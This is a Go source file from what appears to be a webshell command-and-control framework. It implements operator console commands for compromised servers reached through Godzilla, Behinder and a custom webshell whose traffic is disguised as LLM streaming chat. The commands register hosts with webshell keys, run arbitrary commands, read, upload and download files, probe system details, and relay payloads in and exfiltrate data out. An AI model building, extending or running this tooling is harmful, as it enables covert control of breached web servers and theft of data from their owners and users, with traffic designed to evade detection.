package bridge

import (
	"context"
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"xuantong/sdk/workersdk"

	"xuantong/webshelllistener/engines"
)

// ConsoleCommands 实现 listenerworker.ConsoleProvider：节点运维控制台。
//
// 这些命令是操作员在 master「节点控制台」里输入的，用来维护本节点接管的
// webshell 台账，并做即时排障（不经过任务队列）。
func (n *Node) ConsoleCommands() []workersdk.ConsoleCommand {
	return []workersdk.ConsoleCommand{
		{
			Name:    "gsl-host-add",
			Summary: "添加一台哥斯拉（Godzilla）webshell：口令 + 独立密钥 + 加密器",
			Usage:   "gsl-host-add <addr> <pass> <key> [codec] [remark]",
			Run:     n.cmdEngineHostAdd("godzilla"),
		},
		{
			Name:    "bx-host-add",
			Summary: "添加一台冰蝎（Behinder）webshell：只需口令（密钥 = md5(口令)[:16]）",
			Usage:   "bx-host-add <addr> <pass> [lang] [remark]",
			Run:     n.cmdEngineHostAdd("behinder"),
		},
		{
			Name:    "xt-host-add",
			Summary: "添加一台 xuantong_webshell（流量伪装成 LLM 流式对话）：16 位密钥",
			Usage:   "xt-host-add <addr> <key16> [lang] [remark]",
			Run:     n.cmdEngineHostAdd("xuantong_webshell"),
		},
		{
			Name:    "host-list",
			Summary: "列出本节点全部主机",
			Usage:   "host-list",
			Run:     n.cmdHostList,
		},
		{
			Name:    "host-rm",
			Summary: "移除主机",
			Usage:   "host-rm <host_id>",
			Run:     n.cmdHostRm,
		},
		{
			Name:    "exec",
			Summary: "在主机上执行命令（即时，不入任务队列）",
			Usage:   "exec <host_id> <命令>",
			Run:     n.cmdExec,
		},
		{
			Name:    "ls",
			Summary: "列目录（即时）",
			Usage:   "ls <host_id> <路径>",
			Run:     n.cmdLs,
		},
		{
			Name:    "cat",
			Summary: "读文件（base64，默认最多 8KB，防失控）",
			Usage:   "cat <host_id> <路径> [字节数]",
			Run:     n.cmdCat,
		},
		{
			Name:    "put",
			Summary: "上传本地文件到主机",
			Usage:   "put <host_id> <本地路径> <远端路径>",
			Run:     n.cmdPut,
		},
		{
			Name:    "get",
			Summary: "从主机下载文件到本地",
			Usage:   "get <host_id> <远端路径> <本地路径>",
			Run:     n.cmdGet,
		},
		{
			Name:    "info",
			Summary: "重新探测主机信息（主机名 / 本地 IP / 运行账户 / PID）",
			Usage:   "info <host_id>",
			Run:     n.cmdInfo,
		},
		{
			Name:    "close",
			Summary: "关闭会话（下次调用自动重连）",
			Usage:   "close <host_id>",
			Run:     n.cmdClose,
		},
		{
			Name:    "filenode-add",
			Summary: "登记文件节点数据面路由（0xA5/0xA6 中继依赖，顺序同文件节点 config.json 的 routes）",
			Usage:   "filenode-add <host:port> <route0,route1,...,route6> [备注]",
			Run:     n.cmdFileNodeAdd,
		},
		{
			Name:    "filenode-list",
			Summary: "列出已登记的文件节点（含拉取/推送路由）",
			Usage:   "filenode-list",
			Run:     n.cmdFileNodeList,
		},
		{
			Name:    "filenode-rm",
			Summary: "删除文件节点登记",
			Usage:   "filenode-rm <host:port>",
			Run:     n.cmdFileNodeRm,
		},
		{
			Name:    "relay",
			Summary: "直接跑一次 0xA5/0xA6 中继（即时，不入任务队列，排障用）",
			Usage:   "relay <host_id> <0xA5|0xA6> <任务内容>",
			Run:     n.cmdRelay,
		},
	}
}

// cmdRelay 让操作员绕过 master 直接验证文件中继链路：
// 内容格式与 master 下发的完全一致（0xA5 四段 / 0xA6 三段）。
func (n *Node) cmdRelay(ctx context.Context, args []string) (string, error) {
	if len(args) < 3 {
		return "", fmt.Errorf("用法: relay <host_id> <0xA5|0xA6> <数据面地址|凭据|…>")
	}
	return n.Relay(ctx, args[0], normalizeTaskType(args[1]), strings.Join(args[2:], " "))
}

// normalizeTaskType 把操作员输入的类型码归一到规范写法（0xA5 / 0xA6）。
// 注意不能整体 ToUpper："0xA5" 会变成 "0XA5"，比较就失败了。
func normalizeTaskType(s string) string {
	s = strings.TrimSpace(s)
	if strings.EqualFold(s, TaskUpload) {
		return TaskUpload
	}
	if strings.EqualFold(s, TaskDownload) {
		return TaskDownload
	}
	return s
}

// Relay 直接执行一次 0xA5/0xA6 中继（控制台与联调工具共用，不入任务队列）。
func (n *Node) Relay(ctx context.Context, hostID, typ, content string) (string, error) {
	lock := n.store.HostLock(hostID)
	lock.Lock()
	defer lock.Unlock()

	ses, hh, err := n.store.Session(ctx, hostID)
	if err != nil {
		return "", err
	}
	if hh != nil {
		n.ensureInfo(ctx, hostID, ses, hh)
	}
	switch typ {
	case TaskUpload:
		out, err := n.deliverTask(ctx, ses, hostID, NewID("relay"), content)
		if err != nil {
			n.store.DropSession(hostID)
			return "", err
		}
		n.store.Touch(hostID, true, nil)
		return out, nil
	case TaskDownload:
		out, err := n.exfilTask(ctx, ses, hostID, content)
		if err != nil {
			n.store.DropSession(hostID)
			return "", err
		}
		n.store.Touch(hostID, true, nil)
		return out, nil
	}
	return "", fmt.Errorf("类型只能是 0xA5（投递到主机）或 0xA6（从主机回传）")
}

// cmdEngineHostAdd 是三家 add 指令的共用实现。
//
// 参数按引擎分流——这一步由引擎自己解析（engines.Connector），bridge 不认识
// 任何具体引擎的连接方式：
//
//	gsl-host-add <addr> <pass> <key> [codec] [remark]   （哥斯拉）
//	bx-host-add  <addr> <pass> [lang] [remark]          （冰蝎）
//	xt-host-add  <addr> <key16> [lang] [remark]         （xuantong_webshell）
//
// 差别是本质的：哥斯拉的密钥独立且要选加密器；冰蝎只有口令，密钥由
// md5(口令)[:16] 派生；xuantong_webshell 只认 16 位线协议密钥（同时派生
// 伪装对话里的 API Key）。
func (n *Node) cmdEngineHostAdd(engine string) func(context.Context, []string) (string, error) {
	return func(ctx context.Context, args []string) (string, error) {
		conn := engines.ConnectorOf(engine)
		if conn == nil {
			return "", fmt.Errorf("引擎 %q 未实现连接参数解析", engine)
		}
		cred, remark, err := conn.ParseArgs(args)
		if err != nil {
			return "", err
		}
		h := &engines.Host{
			ID:     NewID("h"),
			Engine: engine,
			Addr:   strings.TrimSpace(args[0]),
			Cred:   cred,
			Remark: remark,
		}
		if err := n.store.Add(h); err != nil {
			return "", err
		}

		// 立即探测一次，把基础信息填进台账
		ses, hh, err := n.store.Session(ctx, h.ID)
		if err != nil {
			return fmt.Sprintf("已添加 %s，但首次连接失败: %v", h.ID, err), nil
		}
		info := n.ensureInfo(ctx, h.ID, ses, hh)
		return fmt.Sprintf("已添加并连通 %s\n%s", h.ID, formatInfo(info)), nil
	}
}

// usageOf 返回某引擎在 add 指令里的用法文本。
func usageOf(engine string) string {
	if c := engines.ConnectorOf(engine); c != nil {
		return c.Usage()
	}
	return engine + "-host-add <addr> ..."
}

func (n *Node) cmdHostList(ctx context.Context, args []string) (string, error) {
	hosts := n.store.List()
	if len(hosts) == 0 {
		return "（暂无主机）", nil
	}
	var b strings.Builder
	b.WriteString("ID\t引擎\t地址\t在线\t备注\n")
	for _, h := range hosts {
		online := "离线"
		if h.Online {
			online = "在线"
		}
		fmt.Fprintf(&b, "%s\t%s\t%s\t%s\t%s\n", h.ID, h.Engine, h.Addr, online, h.Remark)
	}
	return b.String(), nil
}

func (n *Node) cmdHostRm(ctx context.Context, args []string) (string, error) {
	if len(args) < 1 {
		return "", fmt.Errorf("用法: host-rm <host_id>")
	}
	if !n.store.Remove(args[0]) {
		return "", fmt.Errorf("主机不存在: %s", args[0])
	}
	return "已移除 " + args[0], nil
}

func (n *Node) cmdExec(ctx context.Context, args []string) (string, error) {
	if len(args) < 2 {
		return "", fmt.Errorf("用法: exec <host_id> <命令>")
	}
	id, cmd := args[0], strings.Join(args[1:], " ")
	ses, _, err := n.store.Session(ctx, id)
	if err != nil {
		return "", err
	}
	out, err := ses.Exec(ctx, cmd)
	if err != nil {
		n.store.DropSession(id)
		return "", err
	}
	n.store.Touch(id, true, nil)
	return out, nil
}

func (n *Node) cmdLs(ctx context.Context, args []string) (string, error) {
	if len(args) < 1 {
		return "", fmt.Errorf("用法: ls <host_id> <路径>")
	}
	id := args[0]
	path := ""
	if len(args) > 1 {
		path = strings.Join(args[1:], " ")
	}
	ses, h, err := n.store.Session(ctx, id)
	if err != nil {
		return "", err
	}
	if path == "" {
		if h.Info != nil {
			path = firstNonEmpty(h.Info["CurrentDir"], h.Info["FileRoot"])
		}
	}
	entries, err := ses.ListDir(ctx, path)
	if err != nil {
		n.store.DropSession(id)
		return "", err
	}
	var b strings.Builder
	fmt.Fprintf(&b, "目录 %s\n", path)
	for _, e := range entries {
		kind := "-"
		if e.IsDir {
			kind = "d"
		}
		fmt.Fprintf(&b, "%s %-10s %12d  %s  %s\n", kind, e.Perm, e.Size, e.Time, e.Name)
	}
	return b.String(), nil
}

func (n *Node) cmdCat(ctx context.Context, args []string) (string, error) {
	if len(args) < 2 {
		return "", fmt.Errorf("用法: cat <host_id> <路径> [字节数]")
	}
	id, path := args[0], args[1]
	limit := 8192
	if len(args) >= 3 {
		fmt.Sscanf(args[2], "%d", &limit)
	}
	ses, _, err := n.store.Session(ctx, id)
	if err != nil {
		return "", err
	}
	data, err := ses.ReadFile(ctx, path)
	if err != nil {
		return "", err
	}
	if limit > 0 && len(data) > limit {
		data = data[:limit]
	}
	return fmt.Sprintf("（%d 字节%s）\n%s", len(data), map[bool]string{true: "，已截断", false: ""}[len(data) >= limit], base64.StdEncoding.EncodeToString(data)), nil
}

func (n *Node) cmdPut(ctx context.Context, args []string) (string, error) {
	if len(args) < 3 {
		return "", fmt.Errorf("用法: put <host_id> <本地路径> <远端路径>")
	}
	data, err := os.ReadFile(args[1])
	if err != nil {
		return "", err
	}
	ses, _, err := n.store.Session(ctx, args[0])
	if err != nil {
		return "", err
	}
	if err := ses.WriteFile(ctx, args[2], data); err != nil {
		return "", err
	}
	return fmt.Sprintf("已写入 %s（%d 字节）", args[2], len(data)), nil
}

func (n *Node) cmdGet(ctx context.Context, args []string) (string, error) {
	if len(args) < 3 {
		return "", fmt.Errorf("用法: get <host_id> <远端路径> <本地路径>")
	}
	ses, _, err := n.store.Session(ctx, args[0])
	if err != nil {
		return "", err
	}
	data, err := ses.ReadFile(ctx, args[1])
	if err != nil {
		return "", err
	}
	if err := os.MkdirAll(filepath.Dir(args[2]), 0o755); err != nil {
		return "", err
	}
	if err := os.WriteFile(args[2], data, 0o644); err != nil {
		return "", err
	}
	return fmt.Sprintf("已保存 %s（%d 字节）", args[2], len(data)), nil
}

func (n *Node) cmdClose(ctx context.Context, args []string) (string, error) {
	if len(args) < 1 {
		return "", fmt.Errorf("用法: close <host_id>")
	}
	n.store.DropSession(args[0])
	return "已关闭 " + args[0] + " 的会话", nil
}

// cmdInfo 强制重探一次主机信息（不看 10 分钟缓存）。
func (n *Node) cmdInfo(ctx context.Context, args []string) (string, error) {
	if len(args) < 1 {
		return "", fmt.Errorf("用法: info <host_id>")
	}
	info, err := n.ProbeInfo(ctx, args[0])
	if err != nil {
		return "", err
	}
	return formatInfo(info), nil
}

func formatInfo(info map[string]string) string {
	rows := []struct{ label, key string }{
		{"主机名", "hostname"},
		{"运行账户", "CurrentUser"},
		{"操作系统", "OsInfo"},
		{"架构", "ProcessArch"},
		{"本地 IP", "LocalIp"},
		{"PID", "CurrentProcess"},
		{"当前目录", "CurrentDir"},
		{"网站根", "FileRoot"},
	}
	var b strings.Builder
	for _, r := range rows {
		v := strings.TrimSpace(info[r.key])
		if v == "" {
			v = "-"
		}
		fmt.Fprintf(&b, "  %-10s %s\n", r.label, v)
	}
	return b.String()
}

// 编译期断言用法保持不变，避免未使用导入。
var _ = time.Now
